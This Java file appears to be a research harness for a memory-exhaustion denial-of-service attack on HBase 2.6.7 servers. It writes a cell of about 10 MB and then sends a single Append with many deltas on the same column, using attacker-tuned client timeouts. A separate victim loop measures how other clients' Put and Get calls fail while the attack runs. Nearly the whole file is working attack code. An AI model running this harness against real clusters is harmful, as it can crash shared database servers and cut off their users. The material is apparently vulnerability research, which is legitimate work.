// OOM-exp hbase:B1 stage-2 harness: stock HBase 2.6.7 client, default settings unless noted.
// Modes (user from HADOOP_USER_NAME):
//   setup                 create table atk (f); Put r:f:q = 10,485,700 B and c:f:q = 1,024 B (0x41); verify by Get
//   append <row> <k>      one Append on <row>, k deltas on f:q, delta i = {(byte) i}; attacker client settings
//   put <row> <len>       Put <row>:f:q = len bytes of 0x41 (R0: b = 10,485,733; re-Put r)
//   get <row>             print the stored f:q value length and last byte
//   itp                   I-tp (a) distinct qualifiers and (c) Increment with equal qualifiers
//   victim <stopfile>     victim loop: every 200 ms Put + Get of a 1 KiB row in table victim
import java.io.File;
import java.util.List;
import org.apache.hadoop.conf.Configuration;
import org.apache.hadoop.hbase.Cell;
import org.apache.hadoop.hbase.CellUtil;
import org.apache.hadoop.hbase.HBaseConfiguration;
import org.apache.hadoop.hbase.HConstants;
import org.apache.hadoop.hbase.TableName;
import org.apache.hadoop.hbase.client.Admin;
import org.apache.hadoop.hbase.client.Append;
import org.apache.hadoop.hbase.client.ColumnFamilyDescriptorBuilder;
import org.apache.hadoop.hbase.client.Connection;
import org.apache.hadoop.hbase.client.ConnectionFactory;
import org.apache.hadoop.hbase.client.Get;
import org.apache.hadoop.hbase.client.Increment;
import org.apache.hadoop.hbase.client.Put;
import org.apache.hadoop.hbase.client.Result;
import org.apache.hadoop.hbase.client.Table;
import org.apache.hadoop.hbase.client.TableDescriptorBuilder;
import org.apache.hadoop.hbase.shaded.protobuf.ProtobufUtil;
import org.apache.hadoop.hbase.shaded.protobuf.generated.ClientProtos.MutationProto.MutationType;
import org.apache.hadoop.hbase.util.Bytes;

public class B1Client {
  static final byte[] F = Bytes.toBytes("f");
  static final byte[] Q = Bytes.toBytes("q");
  static final TableName ATK = TableName.valueOf("atk");
  static final TableName VICTIM = TableName.valueOf("victim");

  static void log(String s) {
    System.out.println(System.currentTimeMillis() + " " + s);
    System.out.flush();
  }

  static byte[] fill(int len) {
    byte[] b = new byte[len];
    java.util.Arrays.fill(b, (byte) 0x41);
    return b;
  }

  public static void main(String[] a) throws Exception {
    String mode = a[0];
    Configuration conf = HBaseConfiguration.create();
    if (mode.equals("append")) {
      // the attacker's own client settings (not server constraints)
      conf.setInt("hbase.client.retries.number", 0);
      conf.setInt("hbase.rpc.timeout", 900000);
      conf.setInt("hbase.client.operation.timeout", 1200000);
    } else if (mode.equals("victim")) {
      conf.setInt("hbase.rpc.timeout", 2000);
      conf.setInt("hbase.client.operation.timeout", 5000);
    }
    try (Connection c = ConnectionFactory.createConnection(conf)) {
      switch (mode) {
        case "setup": setup(c); break;
        case "append": append(c, Bytes.toBytes(a[1]), Integer.parseInt(a[2])); break;
        case "put": put(c, Bytes.toBytes(a[1]), Integer.parseInt(a[2])); break;
        case "get": get(c, Bytes.toBytes(a[1])); break;
        case "itp": itp(c); break;
        case "victim": victim(c, new File(a[1])); break;
        default: throw new IllegalArgumentException(mode);
      }
    }
    System.exit(0);
  }

  static void setup(Connection c) throws Exception {
    try (Admin admin = c.getAdmin()) {
      admin.createTable(TableDescriptorBuilder.newBuilder(ATK)
        .setColumnFamily(ColumnFamilyDescriptorBuilder.of(F)).build());
      log("SETUP created atk");
    }
    put(c, Bytes.toBytes("r"), 10485700);
    put(c, Bytes.toBytes("c"), 1024);
    get(c, Bytes.toBytes("r"));
    get(c, Bytes.toBytes("c"));
  }

  static void put(Connection c, byte[] row, int len) throws Exception {
    try (Table t = c.getTable(ATK)) {
      t.put(new Put(row).addColumn(F, Q, fill(len)));
      log("PUT row=" + Bytes.toString(row) + " len=" + len + " ok");
    }
  }

  static void get(Connection c, byte[] row) throws Exception {
    try (Table t = c.getTable(ATK)) {
      Result r = t.get(new Get(row).addColumn(F, Q));
      byte[] v = r.getValue(F, Q);
      log("GET row=" + Bytes.toString(row) + " cells=" + r.size() + " len="
        + (v == null ? -1 : v.length) + " lastByte=" + (v == null ? "-" : (v[v.length - 1] & 0xff)));
    }
  }

  static void append(Connection c, byte[] row, int k) throws Exception {
    Append ap = new Append(row);
    for (int i = 0; i < k; i++) {
      ap.addColumn(F, Q, new byte[] { (byte) i });
    }
    int reqSize = ProtobufUtil.toMutation(MutationType.APPEND, ap, HConstants.NO_NONCE)
      .getSerializedSize();
    log("APPEND_SEND row=" + Bytes.toString(row) + " k=" + k + " deltas=" + ap.size()
      + " mutationProtoBytes=" + reqSize);
    long t0 = System.currentTimeMillis();
    try (Table t = c.getTable(ATK)) {
      Result r = t.append(ap);
      long t1 = System.currentTimeMillis();
      Cell[] cells = r.rawCells();
      int n = cells == null ? 0 : cells.length;
      String first = n == 0 ? "-" : String.valueOf(cells[0].getValueLength());
      String last = n == 0 ? "-" : String.valueOf(cells[n - 1].getValueLength());
      String lastByte = n == 0 ? "-"
        : String.valueOf(CellUtil.cloneValue(cells[n - 1])[cells[n - 1].getValueLength() - 1] & 0xff);
      log("APPEND_OK cells=" + n + " firstLen=" + first + " lastLen=" + last + " lastByte="
        + lastByte + " ms=" + (t1 - t0));
    } catch (Throwable e) {
      long t1 = System.currentTimeMillis();
      log("APPEND_FAIL ms=" + (t1 - t0) + " " + e.getClass().getName() + ": "
        + String.valueOf(e.getMessage()).replace('\n', ' '));
      Throwable cause = e.getCause();
      int d = 0;
      while (cause != null && d++ < 5) {
        log("  cause " + cause.getClass().getName() + ": "
          + String.valueOf(cause.getMessage()).replace('\n', ' '));
        cause = cause.getCause();
      }
    }
  }

  static void itp(Connection c) throws Exception {
    try (Table t = c.getTable(ATK)) {
      // (a) 10 distinct qualifiers on a fresh row d with 1 KiB old values
      byte[] d = Bytes.toBytes("d");
      Put p = new Put(d);
      for (int i = 0; i < 10; i++) {
        p.addColumn(F, Bytes.toBytes("q" + i), fill(1024));
      }
      t.put(p);
      Append ap = new Append(d);
      for (int i = 0; i < 10; i++) {
        ap.addColumn(F, Bytes.toBytes("q" + i), new byte[] { (byte) i });
      }
      Result r = t.append(ap);
      StringBuilder sb = new StringBuilder();
      boolean ok = r.size() == 10;
      for (Cell cell : r.rawCells()) {
        byte[] v = CellUtil.cloneValue(cell);
        String q = Bytes.toString(CellUtil.cloneQualifier(cell));
        int want = Integer.parseInt(q.substring(1));
        boolean cellOk = v.length == 1025 && v[1023] == 0x41 && v[1024] == (byte) want;
        ok &= cellOk;
        sb.append(q).append(':').append(v.length).append('/').append(v[1024] & 0xff).append(' ');
      }
      log("ITP_A cells=" + r.size() + " " + sb + " oldPlusDelta=" + ok);
      Result g = t.get(new Get(d));
      int stored = 0;
      for (Cell cell : g.rawCells()) {
        if (cell.getValueLength() == 1025) stored++;
      }
      log("ITP_A stored cells of 1025 B: " + stored + " of " + g.size());
      // (c) Increment with 3 equal-qualifier deltas (1, 2, 3) on a counter = 5
      byte[] n = Bytes.toBytes("n");
      t.put(new Put(n).addColumn(F, Q, Bytes.toBytes(5L)));
      Increment inc = new Increment(n);
      inc.addColumn(F, Q, 1L);
      inc.addColumn(F, Q, 2L);
      inc.addColumn(F, Q, 3L);
      Result ir = t.increment(inc);
      StringBuilder sb2 = new StringBuilder();
      for (Cell cell : ir.rawCells()) {
        sb2.append(Bytes.toLong(CellUtil.cloneValue(cell))).append(' ');
      }
      long stored2 = Bytes.toLong(t.get(new Get(n).addColumn(F, Q)).getValue(F, Q));
      log("ITP_C incrementResultCells=" + ir.size() + " values=[" + sb2.toString().trim()
        + "] stored=" + stored2);
    }
  }

  static void victim(Connection c, File stop) throws Exception {
    try (Admin admin = c.getAdmin()) {
      if (!admin.tableExists(VICTIM)) {
        admin.createTable(TableDescriptorBuilder.newBuilder(VICTIM)
          .setColumnFamily(ColumnFamilyDescriptorBuilder.of(F)).build());
      }
      log("VICTIM table ready");
    } catch (Throwable e) {
      log("VICTIM create-fail " + e.getClass().getName());
    }
    byte[] val = fill(1024);
    long i = 0;
    Table t = c.getTable(VICTIM);
    while (!stop.exists()) {
      long start = System.currentTimeMillis();
      byte[] row = Bytes.toBytes("v" + (i % 1000));
      op(t, "put", row, val);
      op(t, "get", row, val);
      i++;
      long sl = 200 - (System.currentTimeMillis() - start);
      if (sl > 0) Thread.sleep(sl);
    }
    t.close();
    log("VICTIM stop");
  }

  static void op(Table t, String op, byte[] row, byte[] val) {
    long s = System.currentTimeMillis();
    try {
      if (op.equals("put")) {
        t.put(new Put(row).addColumn(F, Q, val));
      } else {
        Result r = t.get(new Get(row));
        if (r.getValue(F, Q) == null || r.getValue(F, Q).length != val.length) {
          throw new IllegalStateException("bad value");
        }
      }
      System.out.println(s + " " + op + " ok " + (System.currentTimeMillis() - s));
    } catch (Throwable e) {
      System.out.println(s + " " + op + " fail " + (System.currentTimeMillis() - s) + " "
        + e.getClass().getName());
    }
    System.out.flush();
  }
}
